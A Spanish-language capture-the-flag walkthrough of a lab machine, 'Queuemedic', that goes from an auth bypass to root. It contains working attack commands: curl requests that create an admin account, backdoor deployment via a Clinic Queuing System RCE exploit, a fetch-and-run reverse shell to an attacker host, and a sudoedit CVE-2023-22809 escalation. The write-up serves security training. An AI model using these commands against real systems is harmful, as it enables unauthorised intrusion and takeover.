# Máquina Queuemedic

#### OS: Linux
#### Tier: Dificil
#### IP de ejemplo: 172.17.0.2

## Reconocimiento
comenzamos realizando un escaneo de puertos por tcp con `nmap`:
```
sudo nmap -sS -p- --open --min-rate 5000 -vvv -Pn -n 172.17.0.2
```
```
PORT   STATE SERVICE REASON
80/tcp open  http    syn-ack ttl 64
```

solo un puerto, alojando una web. Al entrar vemos lo siguiente:

![imagen](assets/medic-login.png)

es un panel de login básico. Podemos probar inyecciones SQL pero no son exitosas. El código fuente esconde dos nuevas rutas: 

![imagen](assets/medic-src.png)

registration.php
![imagen](assets/medic-registration.png)

 patient_side.php
 ![imagen](assets/medic-patient.png)
 
 registrémonos en la primera ruta
 
![imagen](assets/medic-created.png)

e intentemos acceder con las credenciales creadas

![imagen](assets/medic-error.png)

parece que alguien debe aprobar nuestra solicitud. Podríamos pensar en XSS pero no es el caso en este campo. 

apliquemos fuzzing de directorios para ver si encontramos más rutas
```
❯ ffuf -c -ic -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u http://172.17.0.2/FUZZ -t 100 -e .php,.html,.txt
```

![imagen](assets/medic-fuzz.png)

vemos muchas rutas, entre las que inmediatamente destacan /backup y /db. Accedamos

![imagen](assets/medic-backup.png)
vamos a descargar ese comprimido a nuestro equipo. 

![imagen](assets/medic-db.png)
haremos lo mismo con este archivo de base de datos

extraemos primero el backup.zip en una carpeta llamada backup:
```
❯unzip -d backup backup.zip
```
y veamos la estructura de la carpeta
```
❯ tree backup -L 1
backup
├── article.html
├── auth.php
├── css
├── db
├── DBConnection.php
├── home.php
├── index.php
├── js
├── login.php
├── LoginRegistration.php
├── manage_patient.php
├── manage_user.php
├── Master.php
├── patient_side.php
├── patients.php
├── queueing.php
├── registration.php
├── reports.php
├── update_account.php
├── users.php
└── view_patient.php
```
vamos a tener mucho por donde mirar. 

Empezando por db/, el paso lógico, vemos que contiene el mismo archivo que nos descargamos, `clinic_queuing_db.db`, vamos a echarle un vistazo con sqlite3
```
❯ sqlite3 db/clinic_queuing_db.db

.tables # <--- listas tablas
.dump # <---- lees toda la información
```
si probamos tanto con la del backup como con la del directorio db vemos cosas distintas, pues esta última está actualizada con mi hash, de la cuenta que creé (aunque aún no está aprobada). De la tabla user_list podemos extraer dos hashes Bcrypt:
```
admin:$2y$10$qItl6Vn7QE8lhl4v3TLZAO1EzzuS3LZn92ShftRmsgDJ9aAs6SESK
jessica:$2y$10$iDHQftaCCEPmdPj/11E3DOGiw3AsOPf6uYBpEAuh8J19oeGuloJIK
```
los dejamos en /tmp/hashes.txt y los vamos rompiendo con rockyou y con el modo 3200 de hashcat, aunque adelanto que sin GPU es un proceso imposible. Desarrollaré este punto como la segunda posibilidad de intrusión.


### Bypass 1: creación de nuevo admin 

El primer paso es bypassear el login, así que investiguemos los archivos relacionados al mismo. 

#### Paso 1: de donde partimos
seguimos investigando los archivos, en LoginRegistration.php vemos que nuestro mensaje de "Your account is still on subject for approval status." viene de que el "status" es 0, cuando este debe ser 1 para que el login funcione correctamente. Esto no es explotable con un mass assignement; debe ser algo de un panel interno.

Si capturamos tráfico con Caido a la hora del login podemos ver llamadas a LoginRegistration.php, lo que nos muestra el mensaje que mencioné, y auth.php parece ser lo que hay detrás:

![imagen](assets/medic-authp.png)

esta condición:
```
}else if((!isset($_SESSION['user_id']) || ...) && (!stristr($_SERVER['PHP_SELF'],'login.php') && !stristr($_SERVER['PHP_SELF'],'registration.php'))){
    header("Location:./login.php"); exit;
}
```
lo que delata es la fuente: `$_SERVER['PHP_SELF']`. Ni `SCRIPT_NAME` ni `basename()`. PHP_SELF es la ruta solicitada *completa*, con `PATH_INFO` incluido. El servidor resuelve /index.php/login.php ejecutando index.php y dejando /login.php como información de ruta. La variable pasa a valer /index.php/login.php, contiene login.php, y la condición de redirección no se cumple.

El script que corre es index.php, pero auth.php cree que estás en la pantalla de login. **Ese desfase es el bug**

#### Paso 2: index.php dispensa tokens
la segunda mitad se encuentra en index.php, la página que lo orquesta todo

```
$page = $_GET['page'] ?? 'home';
(...)
<?php include($page.".php");  ?>
```
$page entra crudo (via de LFI) y decide qué fichero se incluye. Con ?page=manage_user se ejecuta manage_user.php, que es quien emite el token:
```
$_SESSION['formToken']['manage_user'] = password_hash(uniqid(), PASSWORD_DEFAULT);
```

Y save_user valida exactamente esa clave:

```
$allowedToken = $_SESSION['formToken']['manage_user'];
if(!isset($formToken) || $formToken != $allowedToken ...)
```

el detalle más importante es que el token vive en la sesión del servidor. No es un secreto firmado ni un nonce criptográfico que puedas calcular: el servidor lo escupe a cualquiera que renderice la página. Por eso no protege nada. 

Encontrarlo es tan simple como entrar a http://172.17.0.2/index.php/login.php?page=manage_user, donde reside el token, y verlo en el código fuente

![imagen](assets/medic-formtoken.png)

sin embargo, para que funcione, la cookie (PHPSESSID) y este token deben coincidir. Para ello usaremos curl.

>si refrescas la página donde estás viendo el token verás como cambia. Aunque tengas la misma sesión. Usaremos un cookie jar para controlar esto. 

#### Paso 3: la cookie

c.txt es un cookie jar cuya función es atar las tres peticiones a la misma sesión:

1. Establecer la sesión.
2. Pedir el token con esa misma sesión (queda en $_SESSION del servidor).
3. Enviar el token con esa misma sesión.

Si la cookie cambia entre el paso 2 y el 3 o refrescas la página, el token no coincide con el de la sesión del POST y save_user responde Security Check: Form Token is invalid. Por eso usaremos una sesión fresca y posteriormente sacaremos su token
```
❯ curl -sc c.txt 'http://172.17.0.2/index.php/login.php?page=manage_user' -o /dev/null
```

#### Paso 4: el token
```
❯ TOKEN=$(curl -sb c.txt 'http://172.17.0.2/index.php/login.php?page=manage_user' \
    | grep -o 'name="formToken" value="[^"]*"' | head -1 | cut -d'"' -f4)
```
```
❯ echo $TOKEN
$2y$10$...
```


#### Paso 5: el POST que crea el admin
```
if(!empty($user_id)){
    $sql = "UPDATE `user_list` set ... where `user_id` = '{$user_id}'";
}else{
    $sql = "INSERT INTO `user_list` (`fullname`, `username`, `password`, `status`, `type`) VALUES (...)";
}
```

con el token y la cookie frescas, creamos un nuevo usuario
```
❯ curl -s -b c.txt 'http://172.17.0.2/LoginRegistration.php?a=save_user' \
    --data-urlencode "formToken=$TOKEN" \
    --data-urlencode 'fullname=pwn' \
    --data-urlencode 'username=pwn' \
    --data-urlencode 'password=pwn12345' \
    --data-urlencode 'status=1' \
    --data-urlencode 'type=1'
```

deberíamos ver:
```
{"status":"success","msg":"User Account has been added successfully."}
```
ahora podemos autenticarnos en el panel como pwn, con contraseña pwn12345. Debido a que nuestro status es 1, no nos saldrá el error de antes y podremos entrar al panel. 

![imagen](assets/medic-panel.png)


### Bypass 2: cracking del hash de jessica

>Si hemos tratado de tomper los hashes recopilados del dump, podemos ver que no están en las primeras líneas de ningún diccionario estándar. La contraseña de jessica, `j.castro`, es la número 7.257.687 del rockyou.txt. Entonces el approach del rockyou sin GPU y en el modo bcrypt es inpensable. 

debido a que tenemos el nombre y apellido del usuario jessica, cuyo hash tenemos de la base de datos `clinic_queuing_db.db`, podemos usar username-anarchy para hacer una wordlist mucho más adecuada al usuario.

clonamos el repositorio
```
❯git clone https://github.com/urbanadventurer/username-anarchy.git
```
y ejecutamos el script principal con el nombre y apellido 
```
❯ ./username-anarchy jessica castro
```
nos saldrá una wordlist de 14 palabras (las guardamos en /tmp/wordlist). Probemos a usarla contra el hash de jessica (/tmp/hash) 
```
❯ hashcat -a 0 -m 3200 /tmp/hash /tmp/wordlist
```
en segundos nos da la contraseña: `j.castro`


```
backup.zip ──> lectura de fuentes
                    │
                    ▼
        auth.php: comparación sobre PHP_SELF
                    │
                    ▼
        BYPASS (index.php/login.php)
             │              │
             ▼              ▼
   token manage_user     LFI (include $page)
             │              │
             ▼              ▼
      save_user INSERT    RCE (filter chain)
             │
             ▼
      admin + login
```



## Initial Infiltration
una vez dentro del panel, buscamos formas de conseguir ejecución remota de comandos.
Una búsqueda en searchsploit devuelve un script
```
❯ searchsploit clinic queuing system

---------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                        |  Path
---------------------------------------------------------------------- ---------------------------------
Clinic Queuing System 1.0 - RCE                                       | php/webapps/52008.py
---------------------------------------------------------------------- ------------------------------
```
se hace referencia a los CVEs CVE-2024-0264 y CVE-2024-0265. Sin embargo, es probable que el script no nos funcione correctamente. Vamos a clonar este repositorio <insertar enlace>, que es una mejora propia del script original. https://github.com/wh1t3w1s4/CVE-2024-0264-PoC
```
❯ git clone https://github.com/wh1t3w1s4/CVE-2024-0264-PoC
```
y usemos su funcionalidad para crear una backdoor con nombre aleatorio y con las credenciales que ya sacamos el paso anterior:
```
❯ python3 rce.py --user pwn --pass pwn12345 http://172.17.0.2 --deploy
```
probamos a ejecutar un comando en la backdoor:
```
❯ curl http://172.17.0.2/rce_23c25d.php\?0\=id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```
y funciona, excelente. Vamos a establecer una reverse shell. Para ello usaremos el parámetro --cmd del PoC mejorado, sirviendo una reverse shell con python de la siguiente forma:
```
❯ python3 rce.py http://172.17.0.2 --cmd "curl http://172.17.0.1:8000/rev.sh | bash"
```
con el listener activado (ej: puerto 443) y el servidor http en el puerto 8000 con el archivo rev.sh, tal que así:
```
#!/bin/bash

bash -c 'bash -i >& /dev/tcp/172.17.0.1/443 0>&1'
```
recibimos la reverse shell como www-data

## Lateral movement
enumerando el sistema, vemos que el único usuario que aparece es jessica
```
www-data@f15d1e027cb4:/home$ ls -l /home
total 4
drwxr-x--- 1 jessica jessica 4096 Sep 20  2024 jessica
```
el mismo usuario que había en la base de datos filtrada. Podemos probar con la contraseña que conseguimos romper gracias a `username anarchy`
```
www-data@f15d1e027cb4:/home$ su jessica
Password: 
jessica@f15d1e027cb4:/home$ whoami
jessica
```


## Privilege Escalation

procedemos con la enumeración típica de cara a escalada de privilegios, al hacer sudo -l vemos el siguiente permiso a nivel de sudoers:
```
User jessica may run the following commands on f15d1e027cb4:
    (root) NOPASSWD: sudoedit /var/www/html/*
```
GTFObins no muestra ninguna entrada para sudoedit
![imagen](assets/medic-gtfobins.png)

si listamos la versión de sudoedit, un comando de Linux diseñado para editar archivos protegidos sin depender de vi o nano, vemos que es la 1.9.9, la cual poseé una conocida vulnerabilidad: `CVE-2023-22809`


La vunerabilidad reside en que la herramienta toma las variables de usuario SUDO_EDITOR, VISUAL, y EDITOR. Los atacantes pueden inyectar archivos escribibles en estas variables, por ejemplo, EDITOR='vim -- /etc/sudoers'. Vamos a probarlo, para escribir el archivo /etc/sudoers y añadirnos permisos de root.
```
export EDITOR='nano -- /etc/sudoers'
```
dado que el comando debe abrir un archivo en /var/www/html, usamos el siguiente:
```
sudo sudoedit /var/www/html/index.php
```
el archivo que se abre no es index.php, sino /etc/sudoers. Nos añadimos todos los permisos
```
jessica ALL=(ALL) ALL
```

y nos convertimos en root con `sudo su` y la contraseña de jessica. 
```
root@f15d1e027cb4:/home# whoami
root
```

### Resumen: Clinic Queuing System RCE -> hash cracking with custom wordlist -> sudoedit 1.9.9 privilege escalation
